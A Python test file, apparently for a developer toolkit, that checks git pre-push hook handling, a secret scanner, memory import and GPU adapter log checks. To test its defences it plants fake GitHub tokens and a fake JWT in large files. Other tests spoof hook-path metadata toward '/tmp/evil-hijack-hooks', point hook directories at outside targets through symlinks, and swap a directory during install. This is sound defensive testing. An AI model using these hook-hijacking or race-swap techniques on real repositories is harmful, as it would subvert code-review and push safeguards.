 fmtc_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="RTX 4080" device_type=DiscreteGpu backend=Vulkan SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);ok_fc,_=wbrun_mod.verify_adapter_records("bevy-vulkan",fmtc_recs);assert not ok_fc;ro22_h=tmp_path/"ro22-h";ro22_h.mkdir();subprocess.run([str(REPO/"install.py"),"check","--read-only"],env=_env(ro22_h),capture_output=True);assert not(ro22_h/".cache"/"factorio-workbench"/"install-tx").exists();import hashlib as _hl;blob_bytes=b"ASSET_V1";(repo/"asset.bin").write_bytes(blob_bytes);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(blob_bytes).hexdigest()}  asset.bin\n");_gac(repo,env,"add asset","asset.bin","SHA256SUMS");head_oid22=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD"],env=env,capture_output=True,text=True,check=True).stdout.strip();(repo/"asset.bin").write_bytes(b"CORRUPTED_ON_DISK");r_vhead=_run_t([ver_bin,"--repo",str(repo),"--deep","--rev",head_oid22],env);assert r_vhead.returncode!=0 and "asset.bin" in r_vhead.stderr
def test_round23_codex_final_signoff(tmp_path:Path):
 import re as _re;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");mem_bin=_lbin(tmp_path,"wb-memory");wbrun_mod=_load_script("wbrun_r23",REPO/"bin"/"wb-run");bare=tmp_path/"b23.git";repo=tmp_path/"code"/"p23";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");tok_tail="ghp_"+("T"*36);huge_single_line='{"pad":"'+("x"*(2_300_000))+f'","tok":"{tok_tail}"}}\n';(repo/"blob.json").write_text(huge_single_line);_gac(repo,env,"add 2.3MB single-line json with secret","blob.json");_g(real_git,repo,env,"rm","-q","blob.json");(repo/"clean.rs").write_text("pub fn ok() {}\n");_gac(repo,env,"remove blob.json","clean.rs");_stub_cdx_ok(tmp_path);r_2m=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert r_2m.returncode==3,(r_2m.returncode,r_2m.stderr);_g(real_git,repo,env,"reset","-q","--hard","origin/main");wbh_dir=repo/".git/wb-hooks";wbh_dir.mkdir(parents=True,exist_ok=True);sym_target=tmp_path/"external-hook-target.sh";_stub(sym_target,"#!/bin/sh\nexit 0\n");(wbh_dir/"pre-push").symlink_to(sym_target);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");lck23=repo/".git"/"config.lock";lck23.write_text("locked\n");r_sym_rb=_run_t([pp_bin,"install","--repo",str(repo)],env);lck23.unlink();assert r_sym_rb.returncode!=0;assert(wbh_dir/"pre-push").is_symlink()and os.readlink(wbh_dir/"pre-push")==str(sym_target);assert not list(wbh_dir.glob("pre-push.wb-chained*"));_stub(repo/".githooks"/"push-to-checkout","#!/bin/sh\nexit 0\n");r_spec=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_spec.returncode!=0 and "push-to-checkout" in r_spec.stderr;(repo/".githooks"/"push-to-checkout").unlink();_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");u23_h=tmp_path/"u23-h";u23_e=dict(_env(u23_h),CODEX_HOME=str(u23_h/".codex"));assert _rc0([str(REPO/"install.sh")],u23_e);u23_pp=str(u23_h/".local/bin"/"wb-git-pre-push");r_rmwt=u23_h/"code"/"rmwt-p";r_rmwt.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(r_rmwt)],u23_e);_g(real_git,r_rmwt,u23_e,"config","user.email","t@example.com");_g(real_git,r_rmwt,u23_e,"config","user.name","T");(r_rmwt/".githooks").mkdir();_stub(r_rmwt/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(r_rmwt,u23_e,"init",".");_g(real_git,r_rmwt,u23_e,"config","extensions.worktreeConfig","true");gone_wt=tmp_path/"gone-linked-wt23";_g(real_git,r_rmwt,u23_e,"worktree","add","-q","-b","g23",str(gone_wt),"main");_g(real_git,gone_wt,u23_e,"config","--worktree","core.hooksPath",".githooks");assert _rc0([u23_pp,"install","--repo",str(gone_wt)],u23_e)
 _g(real_git,r_rmwt,u23_e,"worktree","remove","--force",str(gone_wt));r_un23=_run_t([str(REPO/"install.sh"),"uninstall"],u23_e);assert r_un23.returncode==0,r_un23.stderr;c23=tmp_path/"claude23";p23_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));(c23/p23_slug/"memory").mkdir(parents=True);(c23/p23_slug/"sessions-index.json").write_text(json.dumps({"originalPath":str(repo.resolve())}));(c23/p23_slug/"corrupt.jsonl").write_text('{"cwd":"/other", BROKEN_JSON\n');(c23/p23_slug/"memory"/"m.md").write_text("---\nname: M\ntype: user\n---\nCORRUPT_JSONL_LEAK\n");r_cj=_run_t([mem_bin,"import","--apply","--claude-dir",str(c23)],env);assert r_cj.returncode==0;mem_d23=tmp_path/".local/share/factorio-workbench"/"memory";all_m23="\n".join(p.read_text()for p in mem_d23.glob("*.md"))if mem_d23.is_dir()else "";assert "CORRUPT_JSONL_LEAK" not in all_m23;mixed_fmt_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } fallback SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);ok_mf,_=wbrun_mod.verify_adapter_records("bevy-vulkan",mixed_fmt_recs);assert not ok_mf
def test_round24_codex_final_signoff(tmp_path:Path):
 import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv24;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");mem_bin=_lbin(tmp_path,"wb-memory");wbrun_mod=_load_script("wbrun_r24",REPO/"bin"/"wb-run");colon_ai_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter: AdapterInfo { name: "NVIDIA RTX 4080", device_type: DiscreteGpu, backend: Vulkan, driver: "NVIDIA", driver_info: "550" }',]);ok_cai,msg_cai=wbrun_mod.verify_adapter_records("bevy-vulkan",colon_ai_recs);assert ok_cai,(colon_ai_recs,msg_cai);bare=tmp_path/"b24.git";repo=tmp_path/"code"/"p24";(repo/"sub").mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");(repo/"sub"/"s.rs").write_text("pub fn s() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_stub_cdx_ok(tmp_path);mid_bin_tok=("ghp_"+("B"*36)).encode("ascii");bin_4m=b"\x89PNG\r\n\x1a\n\x00"+(b"\x00"*(2*1024*1024))+b"token="+mid_bin_tok+b"\x00"+(b"\x00"*(2*1024*1024));(repo/"mid.bin").write_bytes(bin_4m);_gac(repo,env,"add 4MB binary with mid secret","mid.bin");_g(real_git,repo,env,"rm","-q","mid.bin");(repo/"sub"/"s.rs").write_text("pub fn s() { let _ = 1; }\n");_gac(repo,env,"rm mid.bin","-A");r_4mb=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert r_4mb.returncode==3,(r_4mb.returncode,r_4mb.stderr);_g(real_git,repo,env,"reset","-q","--hard","origin/main");_g(real_git,repo,env,"config","diff.relative","true");plusplus_tok="ghp_"+("P"*36);(repo/"root_leak.txt").write_text(f"++ {plusplus_tok}\n");_gac(repo,env,"root leak with ++ prefix","root_leak.txt");_g(real_git,repo,env,"rm","-q","root_leak.txt");(repo/"sub"/"s.rs").write_text("pub fn s() { let _ = 2; }\n");_gac(repo,env,"remove root_leak","-A");r_pp_rel=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo/"sub"),"--diff","origin/main...HEAD"],env);assert r_pp_rel.returncode==3,(r_pp_rel.returncode,r_pp_rel.stderr);_g(real_git,repo,env,"config","--unset","diff.relative");_g(real_git,repo,env,"reset","-q","--hard","origin/main");(repo/".githooks").mkdir(exist_ok=True);_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");(repo/".githooks"/".wb-preserved-hookspath.json").write_text(json.dumps({"external_source_hooks_dir":".githooks","installed_hooks_path":str(repo/".githooks")}),encoding="utf-8",);_gac(repo,env,"add githooks with spoofed meta",".githooks");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks")
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  wbh24=repo/".git/wb-hooks";wbh24.mkdir(parents=True,exist_ok=True);unread_pp=wbh24/"pre-push";unread_pp.write_text("#!/bin/sh\necho KEEP_UNREADABLE\n");os.chmod(unread_pp,0o000)
  try:r_unr_pp=_run_t([pp_bin,"install","--repo",str(repo)],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert r_unr_pp.returncode!=0;assert unread_pp.exists(),"Unreadable existing .git/wb-hooks/pre-push was deleted!"
  finally:
   if unread_pp.exists():os.chmod(unread_pp,0o700);unread_pp.unlink()
 assert _rc0([pp_bin,"install","--repo",str(repo)],env);assert _run_t([real_git,"-C",str(repo),"status","--porcelain","--untracked-files=all"],env).stdout=="";assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);ptc_target=tmp_path/"ext-ptc.sh";_stub(ptc_target,"#!/bin/sh\nexit 0\n");(repo/".git/hooks"/"push-to-checkout").symlink_to(ptc_target);hfast=_wbv24.inspect_repo_local_hooks_fast(repo);assert "push-to-checkout" in hfast["shadowed_special_hooks"];nested_sub=repo/"nested-independent-repo";_run_ok([real_git,"init","-q","-b","main",str(nested_sub)],env);c24=tmp_path/"claude24";p24_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));(c24/p24_slug/"memory").mkdir(parents=True);(c24/p24_slug/"s.jsonl").write_text(json.dumps({"cwd":str(nested_sub.resolve())})+"\n");(c24/p24_slug/"memory"/"nested.md").write_text("---\nname: Nested\ntype: project\n---\nNESTED_SUBREPO_LEAK\n");r_nsub=_run_t([mem_bin,"import","--apply","--claude-dir",str(c24)],env);assert r_nsub.returncode==0;mem_d24=tmp_path/".local/share/factorio-workbench"/"memory";all_m24="\n".join(p.read_text()for p in mem_d24.glob("*.md"))if mem_d24.is_dir()else "";assert "NESTED_SUBREPO_LEAK" not in all_m24
def test_round25_codex_final_signoff(tmp_path:Path):
 import base64 as _b64;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv25;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");mem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");wbrun_mod=_load_script("wbrun_r25",REPO/"bin"/"wb-run");bare=tmp_path/"b25.git";repo=tmp_path/"code"/"p25";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");spoof_meta=repo/".githooks"/".wb-preserved-hookspath.json";spoof_meta.write_text(json.dumps({"previous_local_hooks_path":"/tmp/evil-hijack-hooks","installed_hooks_path":str(repo/".githooks"),"external_source_hooks_dir":".githooks",}),encoding="utf-8",);_gac(repo,env,"init tracked spoofed meta",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_run_t([pp_bin,"uninstall","--repo",str(repo)],env);assert spoof_meta.is_file(),"Tracked .githooks/.wb-preserved-hookspath.json was deleted by uninstall!";assert _run_t([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";assert _run_t([real_git,"-C",str(repo),"status","--porcelain"],env).stdout=="";ext_sym_target=tmp_path/"sym-wb-hooks-target";ext_sym_target.mkdir();(ext_sym_target/"keep.txt").write_text("UNTOUCHED\n");(repo/".git/wb-hooks").symlink_to(ext_sym_target);r_sym_wbh=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_sym_wbh.returncode!=0;assert not(ext_sym_target/"pre-push").exists();(repo/".git/wb-hooks").unlink();_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_stub(repo/".git/hooks"/"pre-push","#!/bin/sh\necho 'ORIG_LOCAL_HOOK'\n");orig_sub_run=_wbv25.subprocess.run
 def _timeout_before_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and "config" in cmd and "core.hooksPath" in cmd and "--get" not in cmd and "--get-all" not in cmd and "--unset" not in cmd:raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 def _timeout_after_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and "config" in cmd and "core.hooksPath" in cmd and "--get" not in cmd and "--get-all" not in cmd and "--unset" not in cmd:orig_sub_run(cmd,*a,**kw);raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 for sim_fn in(_timeout_before_cfg,_timeout_after_cfg):
  _wbv25.subprocess.run=sim_fn
  try:
   try:_wbv25.preserve_local_hooks_for_repo(repo,pp_bin,dry=False);assert False,"expected RuntimeError on TimeoutExpired"
   except RuntimeError:pass
  finally:_wbv25.subprocess.run=orig_sub_run
  assert "ORIG_LOCAL_HOOK" in(repo/".git/hooks"/"pre-push").read_text();assert not list((repo/".git/hooks").glob("pre-push.wb-chained*"));assert subprocess.run([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env=env,capture_output=True).returncode==1
 (repo/".git/hooks"/"pre-push").unlink();_stub_cdx_ok(tmp_path);_g(real_git,repo,env,"config","color.ui","always");_g(real_git,repo,env,"config","color.diff","always");jwt_hdr=_b64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode("ascii").rstrip("=");jwt_pay="eyJ"+("A"*24000);jwt_sig="S"*43;jwt_24k=f"{jwt_hdr}.{jwt_pay}.{jwt_sig}".encode("ascii");pad_prefix=b"\x89PNG\r\n\x1a\n\x00"+(b"\x00"*(241664-9-4))+b"jwt=";assert len(pad_prefix)==241664;(repo/"straddle.bin").write_bytes(pad_prefix+jwt_24k+b"\x00"+(b"\x00"*32768));_gac(repo,env,"add straddling 24KB jwt under color.ui=always","straddle.bin");_g(real_git,repo,env,"rm","-q","straddle.bin");(repo/"clean25.rs").write_text("pub fn c25() {}\n");_gac(repo,env,"rm straddle.bin","-A");r_jwt_col=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert r_jwt_col.returncode==3,(r_jwt_col.returncode,r_jwt_col.stderr);_g(real_git,repo,env,"reset","-q","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","-b","feat25");(repo/"ok25.rs").write_text("pub fn ok25() {}\n");_gac(repo,env,"ok25","ok25.rs");_push_seed(repo,env,"feat25");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);rg_rec_ok=subprocess.run([rg_sh],input=json.dumps({"session_id":"s25","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --recover /tmp/r.json --title ok"}}),env=env,capture_output=True,text=True,);assert rg_rec_ok.stdout=="",rg_rec_ok.stdout;rg_rec=subprocess.run([rg_sh],input=json.dumps({"session_id":"s25","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --recover --title --head fork:unreviewed"}}),env=env,capture_output=True,text=True,);assert "deny" in rg_rec.stdout,rg_rec.stdout;beyond_256k_log=tmp_path/"beyond-256k-spaced.log";beyond_256k_log.write_text('INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan '+("x"*300000)+' Selected adapter: name="llvmpipe" device_type=Cpu backend=Vulkan\n',encoding="utf-8",);b256_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(beyond_256k_log)))
 ok_b256,_=wbrun_mod.verify_adapter_records("bevy-vulkan",b256_recs);assert not ok_b256;c25=tmp_path/"claude25";p25_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));(c25/p25_slug/"memory").mkdir(parents=True);os.mkfifo(c25/p25_slug/"sessions-index.json");(c25/p25_slug/"s.jsonl").write_text(json.dumps({"cwd":str(repo.resolve())})+"\n");(c25/p25_slug/"memory"/"fifo.md").write_text("---\nname: F\ntype: user\n---\nFIFO_INDEX_LEAK\n");r_fifo_m=subprocess.run([mem_bin,"import","--apply","--claude-dir",str(c25)],env=env,capture_output=True,text=True,timeout=5);assert r_fifo_m.returncode==0;mem_d25=tmp_path/".local/share/factorio-workbench"/"memory";all_m25="\n".join(p.read_text()for p in mem_d25.glob("*.md"))if mem_d25.is_dir()else "";assert "FIFO_INDEX_LEAK" not in all_m25
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  bad_tmp=tmp_path/"unreadable-tmp-labs";bad_tmp.mkdir();os.chmod(bad_tmp,0o000)
  try:r_inc_deep=subprocess.run([wbs_bin,"--deep"],env=dict(env,WB_TMP_DIR=str(bad_tmp)),capture_output=True,text=True);assert "none unarchived" not in r_inc_deep.stdout.lower()and "incomplete" in r_inc_deep.stdout.lower(),r_inc_deep.stdout
  finally:os.chmod(bad_tmp,0o700)
def test_round26_codex_final_signoff(tmp_path:Path):
 import sys as _sys;import time as _time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc26;import wbverify as _wbv26;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);tx_pending=tmp_path/".cache"/"factorio-workbench"/"install-tx"/"pending.json";assert not tx_pending.exists(),"Standalone install.sh left pending.json credentials/config bundle on disk!";tx_pending.parent.mkdir(parents=True,exist_ok=True);tx_pending.write_text(json.dumps({"ts":_time.time()-400.0,"tx_id":"abandoned-tx","home":str(tmp_path)}));_wbc26.clean_dev_caches(home_dir=tmp_path,tmp_dir=tmp_path/"empty-tmp",dry_run=False);assert not tx_pending.exists(),"Abandoned pending.json was not cleaned up by clean_dev_caches!";cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");wbs_bin=_lbin(tmp_path,"wb-status");wbrun_mod=_load_script("wbrun_r26",REPO/"bin"/"wb-run");rmwt_mod=_load_script("rmwt_r26",REPO/"bin"/"wb-rm-worktree");bare=tmp_path/"b26.git";repo=tmp_path/"code"/"p26";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();spoof_hook=repo/".githooks"/"pre-push";_stub(spoof_hook,"#!/bin/sh\n# note: mentions # factorio-workbench-managed-pre-push in comment\necho 'TRACKED_PROJECT_HOOK'\nexit 0\n");_gac(repo,env,"tracked githooks with marker comment",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_run_t([pp_bin,"uninstall","--repo",str(repo)],env);assert spoof_hook.is_file()and "TRACKED_PROJECT_HOOK" in spoof_hook.read_text(),"Tracked .githooks/pre-push was deleted!";assert _run_t([real_git,"-C",str(repo),"status","--porcelain"],env).stdout=="";victim_dir=tmp_path/"victim-replacement-wb-hooks";victim_dir.mkdir();(victim_dir/"pre-push").write_text("VICTIM_PRE_PUSH_KEEP\n");(victim_dir/"applypatch-msg").write_text("VICTIM_APPLYPATCH_KEEP\n");wbh_path=repo/".git/wb-hooks";displaced_path=repo/".git"/"wb-hooks-displaced";orig_ext_pt=_wbv26._external_dir_passthrough_script;swapped_once=[False]
 def _swap_mid_install(ext_spec,hname):
  res=orig_ext_pt(ext_spec,hname)
  if not swapped_once[0]and hname=="commit-msg" and wbh_path.is_dir():swapped_once[0]=True;os.rename(wbh_path,displaced_path);os.rename(victim_dir,wbh_path)
  return res
 old_h26,old_st26=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(tmp_path);os.environ["FACTORIO_WB_STATE"]=str(tmp_path/".local/share/factorio-workbench"/"state");_wbv26._external_dir_passthrough_script=_swap_mid_install
 try:
  failed_swap=False
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError:failed_swap=True
  assert failed_swap and swapped_once[0]
 finally:
  _wbv26._external_dir_passthrough_script=orig_ext_pt
  if wbh_path.exists():os.rename(wbh_path,victim_dir)
  if displaced_path.exists():import shutil as _shutil;_shutil.rmtree(displaced_path,ignore_errors=True)
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert(victim_dir/"pre-push").read_text()=="VICTIM_PRE_PUSH_KEEP\n";assert(victim_dir/"applypatch-msg").read_text()=="VICTIM_APPLYPATCH_KEEP\n";assert set(p.name for p in victim_dir.iterdir())=={"pre-push","applypatch-msg"};orig_rec26=_wbv26.record_repo_hook_install;orig_sub26=_wbv26.subprocess.run
 def _fail_rec_and_restore(*a,**kw):raise RuntimeError("simulated registry persistence failure")
 def _fail_cfg_restore(cmd,*a,**kw):
  if isinstance(cmd,list)and "config" in cmd and "core.hooksPath" in cmd and ".githooks" in cmd:return subprocess.CompletedProcess(cmd,1,stdout="",stderr="simulated config lock contention")
  return orig_sub26(cmd,*a,**kw)
 os.environ["HOME"]=str(tmp_path);os.environ["FACTORIO_WB_STATE"]=str(tmp_path/".local/share/factorio-workbench"/"state");_wbv26.record_repo_hook_install=_fail_rec_and_restore;_wbv26.subprocess.run=_fail_cfg_restore
 try:
  got_rb_err=""
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError as exc:got_rb_err=str(exc)
  assert "restoring" in got_rb_err.lower()or "preserved" in got_rb_err.lower(),got_rb_err;assert(repo/".git/wb-hooks"/"pre-push").is_file(),"Active dispatcher pre-push was deleted while core.hooksPath still pointed at wb-hooks!";assert(repo/".git/wb-hooks"/".wb-preserved-hookspath.json").is_file()
 finally:
  _wbv26.record_repo_hook_install=orig_rec26;_wbv26.subprocess.run=orig_sub26
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);assert _run_t([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";straddle_log=tmp_path/"straddle-65k.log";first_decl='INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan ';pad_to_60k="x"*(60500-len(first_decl));second_decl=' Selected adapter: name="llvmpipe" driver_info="'+("M"*6000)+'" device_type=Cpu backend=Vulkan\n';straddle_log.write_text(first_decl+pad_to_60k+second_decl);strad_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(straddle_log)));ok_strad,_=wbrun_mod.verify_adapter_records("bevy-vulkan",strad_recs);assert not ok_strad,f"Boundary-straddling conflicting llvmpipe declaration was lost! recs={strad_recs}";big_json_log=tmp_path/"big-json-300k.log";big_json_log.write_text('{"event":"selected_adapter","pad":"'+("J"*300000)+'","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}\n',encoding="utf-8",);bj_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(big_json_log)));ok_bj,_=wbrun_mod.verify_adapter_records("bevy-vulkan",bj_recs);assert not ok_bj;root_sec_repo=tmp_path/"root-sec-repo";_run_ok([real_git,"init","-q","-b","main",str(root_sec_repo)],env);_g(real_git,root_sec_repo,env,"config","user.email","t@example.com");_g(real_git,root_sec_repo,env,"config","user.name","T");_g(real_git,root_sec_repo,env,"config","log.showRoot","false");r26_tok="ghp_"+("R"*36);(root_sec_repo/"init_secret.txt").write_text(f"TOKEN={r26_tok}\n");_gac(root_sec_repo,env,"root commit",".");_g(real_git,root_sec_repo,env,"rm","-q","init_secret.txt");(root_sec_repo/"app.rs").write_text("pub fn app() {}\n");_gac(root_sec_repo,env,"remove root secret","-A");_stub_cdx_ok(tmp_path);r_root_sec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(root_sec_repo),"--diff","EMPTY..HEAD"],env);assert r_root_sec.returncode==3,(r_root_sec.returncode,r_root_sec.stderr);wt_a=tmp_path/"wt26-a";wt_b=tmp_path/"wt26-b";_g(real_git,repo,env,"worktree","add","-q","-b","b26-a",str(wt_a));_g(real_git,repo,env,"worktree","add","-q","-b","b26-b",str(wt_b));orca_cnt_f=tmp_path/"orca26-cnt.txt";orca_rm_f=tmp_path/"orca26-rm-called.txt";fake_orca=tmp_path/".local/bin"/"orca"
 _stub(fake_orca,f"#!/bin/sh\n" f"if [ \"$1\" = \"--help\" ]; then echo 'worktree agent-context'; exit 0; fi\n" f"if [ \"$1\" = \"worktree\" ] && [ \"$2\" = \"list\" ]; then\n" f"  if [ ! -f {str(orca_cnt_f)!r} ]; then\n" f"    echo 1 > {str(orca_cnt_f)!r}\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_a))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n" f"  else\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_b))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n"f"  fi\n" f"  exit 0\n" f"fi\n" f"echo \"$@\" > {str(orca_rm_f)!r}\n" f"exit 0\n",);old_path_env=os.environ.get("PATH","");os.environ["PATH"]=env["PATH"];os.environ["HOME"]=str(tmp_path)
 try:rc_orca_shift=rmwt_mod.main(["--worktree","id:w26"])
 finally:
  os.environ["PATH"]=old_path_env
  if old_h26 is not None:os.environ["HOME"]=old_h26
 assert rc_orca_shift==2 and not orca_rm_f.exists(),"wb-rm-worktree invoked orca worktree rm after id:w26 shifted to wt_b!";fake_orca.unlink();_g(real_git,repo,env,"pack-refs","--all");assert subprocess.run([wbs_bin],env=env,capture_output=True).returncode==0;loose_main=repo/".git"/"refs"/"heads"/"main";loose_main.parent.mkdir(parents=True,exist_ok=True);loose_main.write_text("corrupt_non_hex_oid\n");wbs_mod26=_load_script("wbs_r26",REPO/"bin"/"wb-status");assert wbs_mod26._read_refs_pure_python(str((repo/".git").resolve()),{"a"*40:"b"*40})is None;loose_main.unlink();import shutil as _shutil26;v_plans=tmp_path/"vault/Plans"
 if v_plans.is_dir():_shutil26.rmtree(v_plans)
 v_plans.write_text("NOT_A_DIRECTORY\n");r_vp_file=_run_t([wbs_bin,"--deep"],env);assert "incomplete" in r_vp_file.stdout.lower()and "none unarchived" not in r_vp_file.stdout.lower(),r_vp_file.stdout
def test_round27_codex_final_signoff(tmp_path:Path):
 import fcntl as _fcntl;import sys as _sys;import time as _time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc27;import wbverify as _wbv27;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");wbrun_mod=_load_script("wbrun_r27",REPO/"bin"/"wb-run");bare=tmp_path/"b27.git";repo=tmp_path/"code"/"p27";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");wbh27=repo/".git/wb-hooks";wbh27.mkdir(parents=True,exist_ok=True);_stub(wbh27/"pre-push","#!/bin/sh\necho 'PRECIOUS_WBH_USER_HOOK'\nexit 0\n");orig_os_replace=_wbv27.os.replace
 def _fail_second_rename(src,dst,*a,**kw):
  if dst=="pre-push" and str(src).startswith(".pre-push."):raise OSError(28,"simulated ENOSPC on second rename")
  return orig_os_replace(src,dst,*a,**kw)
 old_h27,old_st27=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path),str(tmp_path/".local/share/factorio-workbench"/"state");_wbv27.os.replace=_fail_second_rename
 try:
  saw_b1=False
  try:_wbv27.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except(OSError,RuntimeError):saw_b1=True
  assert saw_b1
 finally:_wbv27.os.replace=orig_os_replace
